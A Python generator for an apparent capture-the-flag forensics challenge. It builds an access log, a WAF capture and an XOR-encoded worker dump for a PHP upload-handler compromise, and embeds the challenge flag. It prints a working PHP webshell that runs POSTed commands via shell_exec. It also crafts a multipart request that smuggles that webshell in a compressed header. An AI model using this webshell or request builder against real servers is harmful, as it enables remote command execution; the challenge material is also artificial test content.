#!/usr/bin/env python3
"""Builds the incident artifact pack for forensics-php2shell-replay.

Everything here is deterministic: a fixed seed drives the "normal" traffic, and
the malicious request, the WAF capture and the worker dump are all generated
from the same session id and payload so the three files agree with each other.

Run from the challenge root:  python3 src/gen_incident.py
"""
import base64
import gzip
import hashlib
import json
import pathlib
import datetime
import random

ROOT = pathlib.Path(__file__).resolve().parent.parent
DIST = ROOT / "dist"
SEED = 20261112
FLAG = "rectf26{php2sh3ll_l3ft_4_tr41l_1n_th3_w0rk3r}"
REVISION = "a91f3c7d42"
SESS = "7f3a2c91be04"
ATTACKER = "45.137.21.88"
HOST = "files.paperdesk.example"
BOUNDARY = "----WebKitFormBoundaryQn7TaPzL2mRk9"
WEBSHELL = "cache/ab12cd34ef.php"

PAYLOAD = f"""<?php
/* paperdesk upload handler - "session helper" */
define('IMPLANT_REVISION', '{REVISION}');
$k = isset($_POST['k']) ? $_POST['k'] : '';
if ($k === 'e3b0c44298fc') {{
    if (isset($_POST['c'])) {{ echo shell_exec($_POST['c']); }}
}}
"""


def chunked(body: bytes, chunk: int = 4096) -> bytes:
    out = b""
    for i in range(0, len(body), chunk):
        piece = body[i:i + chunk]
        out += f"{len(piece):x}\r\n".encode() + piece + b"\r\n"
    return out + b"0\r\n\r\n"


def multipart_body() -> bytes:
    b = BOUNDARY
    out = bytearray()

    def field(name: str, value: str) -> None:
        out.extend(f"--{b}\r\nContent-Disposition: form-data; name=\"{name}\"\r\n\r\n{value}\r\n".encode())

    field("PHP_SESSION_UPLOAD_PROGRESS", "1")

    # the CVE's shape: a deep stack of nested file fields with empty filenames
    name = "f"
    for depth in range(64):
        name += "[0]"
    for i in range(6):
        out.extend(
            f"--{b}\r\nContent-Disposition: form-data; name=\"{name}[{i}]\"; filename=\"\"\r\n"
            f"Content-Type: application/octet-stream\r\n\r\n\r\n".encode())

    # ... and one part carrying thousands of headers. multipart_buffer_headers()
    # stores each of them without a limit, which is what turns 5 bytes on the
    # wire into hundreds of bytes in the worker.
    smuggled = base64.b64encode(gzip.compress(PAYLOAD.encode(), 9)).decode()
    out.extend(f"--{b}\r\nContent-Disposition: form-data; name=\"blob\"; filename=\"t.bin\"\r\n".encode())
    out.extend(b"Content-Type: application/octet-stream\r\n")
    for i in range(3000):
        out.extend(f"X-Junk-{i:04d}: {'A' * 5}\r\n".encode())
    out.extend(f"X-Client-Trace: {smuggled}\r\n".encode())
    out.extend(b"\r\n")
    out.extend(b"MZ\x90\x00" + bytes(range(64)) + b"\r\n")
    out.extend(f"--{b}--\r\n".encode())
    return bytes(out)


def http_request() -> bytes:
    body = chunked(multipart_body())
    head = (
        f"POST /files/upload.php?PHP_SESSION_UPLOAD_PROGRESS=1&sess={SESS} HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        f"User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36\r\n"
        f"Cookie: PHPSESSID={SESS}; desk_lang=en\r\n"
        f"Content-Type: multipart/form-data; boundary={BOUNDARY}\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"X-Forwarded-For: {ATTACKER}\r\n"
        f"\r\n"
    ).encode()
    return head + body


def normal_traffic(rng: random.Random) -> list[str]:
    paths = ["/", "/files/", "/files/login.php", "/assets/app.js", "/assets/app.css",
             "/files/list.php", "/api/ping", "/favicon.ico", "/files/search.php?q=audit",
             "/files/report.php?id=%d"]
    agents = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "curl/8.5.0",
              "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2)"]
    ips = [f"10.4.{rng.randint(0,9)}.{rng.randint(2,250)}" for _ in range(24)]
    out = []
    t = int(datetime.datetime(2026, 11, 12, 2, 14, 7,
                              tzinfo=datetime.timezone.utc).timestamp())
    for _ in range(900):
        t += rng.randint(1, 9)
        p = rng.choice(paths)
        if "%d" in p:
            p = p % rng.randint(1, 40)
        code = rng.choice([200, 200, 200, 304, 404])
        size = 0 if code == 304 else rng.randint(180, 9000)
        stamp = _stamp(t)
        out.append(f'{rng.choice(ips)} - - [{stamp}] "GET {p} HTTP/1.1" {code} {size} "-" "{rng.choice(agents)}"')
    return out, t


def _stamp(t: int) -> str:
    import time
    return time.strftime("%d/%b/%Y:%H:%M:%S +0000", time.gmtime(t))


def scanner_lines(base_t: int) -> list[str]:
    """Noise: another host probing the same parameter, and getting nowhere."""
    out = []
    for i, off in enumerate((-7200, -7180, -7160, -500, -480)):
        t = base_t + off
        out.append(f'193.32.162.11 - - [{_stamp(t)}] "POST /files/upload.php?PHP_SESSION_UPLOAD_PROGRESS=1 HTTP/1.1" '
                   f'{rng_code(i)} 0 "-" "python-requests/2.31.0"')
    return out


def rng_code(i: int) -> int:
    return [404, 404, 403, 404, 404][i % 5]


def attack_lines(base_t: int) -> list[str]:
    t = base_t + 40
    lines = [
        # recon, a few days earlier
        f'{ATTACKER} - - [{_stamp(base_t - 90000)}] "GET /files/upload.php HTTP/1.1" 200 3812 "-" "curl/8.5.0"',
        f'{ATTACKER} - - [{_stamp(base_t - 89990)}] "POST /files/upload.php HTTP/1.1" 302 0 "-" "curl/8.5.0"',
        # the exploit: chunked multipart, no Content-Length, session progress field
        f'{ATTACKER} - - [{_stamp(t)}] "POST /files/upload.php?PHP_SESSION_UPLOAD_PROGRESS=1&sess={SESS} HTTP/1.1" 500 0 "-" "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36"',
        f'{ATTACKER} - - [{_stamp(t + 3)}] "POST /files/upload.php?PHP_SESSION_UPLOAD_PROGRESS=1&sess={SESS} HTTP/1.1" 500 0 "-" "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36"',
        f'{ATTACKER} - - [{_stamp(t + 6)}] "POST /files/upload.php?PHP_SESSION_UPLOAD_PROGRESS=1&sess={SESS} HTTP/1.1" 500 0 "-" "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36"',
        # workers come back, and now there is a handler nobody deployed
        f'{ATTACKER} - - [{_stamp(t + 61)}] "POST /files/{WEBSHELL} HTTP/1.1" 200 27 "-" "curl/8.5.0"',
        f'{ATTACKER} - - [{_stamp(t + 72)}] "POST /files/{WEBSHELL} HTTP/1.1" 200 118 "-" "curl/8.5.0"',
        f'{ATTACKER} - - [{_stamp(t + 81)}] "POST /files/{WEBSHELL} HTTP/1.1" 200 40 "-" "curl/8.5.0"',
        f'{ATTACKER} - - [{_stamp(t + 96)}] "GET /files/{WEBSHELL} HTTP/1.1" 200 0 "-" "curl/8.5.0"',
        # and then the door closes
        f'{ATTACKER} - - [{_stamp(t + 240)}] "POST /files/{WEBSHELL} HTTP/1.1" 404 196 "-" "curl/8.5.0"',
    ]
    return lines


def worker_dump(base_t: int) -> str:
    """A mod_php child's state as the IR tooling dumped it."""
    key = hashlib.sha256(REVISION.encode()).digest()
    region = bytearray()
    secret = {
        "host": HOST,
        "implant_path": "/files/" + WEBSHELL,
        "implant_revision": REVISION,
        "session": SESS,
        "operator": "sink-04",
        "exfil": "https://relay.invalid/put",
        "stolen": FLAG,
    }
    blob = json.dumps(secret, separators=(",", ":")).encode()
    region.extend(blob)
    region.extend(b"\x00" * ((-len(region)) % 16))
    enc = bytes(b ^ key[i % len(key)] for i, b in enumerate(region))

    lines = []
    lines.append(f"# php-fpm worker state dump  pid=4412  ts={_stamp(base_t + 300)}")
    lines.append("# tool: ir-fpmdump 1.2  (modules: zend, rfc1867, session)")
    lines.append("")
    lines.append("php_version      = 8.4.26")
    lines.append("sapi             = apache2handler (prefork, worker)  pid 4412")
    lines.append("request_state    = RS_DONE")
    lines.append(f"last_request     = {{{_stamp(base_t + 61)}}} POST /files/{WEBSHELL}")
    lines.append(f"session.id       = {SESS}")
    lines.append("session.mod_data = 0x7f9e2c4a1b80   # dangling: freed during rfc1867 END cleanup")
    lines.append("session.send_cookie = 0x01          # inherited from the previous request (BG not reset)")
    lines.append("rfc1867.state    = aborted (OOM inside php_url_encode)")
    lines.append("note             = dumper found a live buffer at mod_data; dumped 512 bytes")
    lines.append("dump.key_source  = sha256(IMPLANT_REVISION)")
    lines.append("dump.encoding    = xor(plaintext, digest)  # digest = key_source, repeated")
    lines.append("dump.bytes       = 512")
    lines.append("dump.data        =")
    for i in range(0, len(enc), 32):
        row = enc[i:i + 32]
        lines.append("  " + "".join(f"{b:02x}" for b in row))
    lines.append("")
    lines.append("# end of dump")
    return "\n".join(lines) + "\n"


def main() -> int:
    DIST.mkdir(parents=True, exist_ok=True)
    rng = random.Random(SEED)
    normal, base_t = normal_traffic(rng)
    log = normal + scanner_lines(base_t) + attack_lines(base_t)
    log.sort(key=lambda ln: ln.split('[')[1].split(']')[0])
    (DIST / "access.log").write_text("\n".join(log) + "\n")

    req = http_request()
    (DIST / "waf-capture.http").write_bytes(req)

    (DIST / "worker-pid-4412.state").write_text(worker_dump(base_t))

    print(f"[+] access.log          {len(log)} lines")
    print(f"[+] waf-capture.http    {len(req)} bytes")
    print(f"[+] worker state        written")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
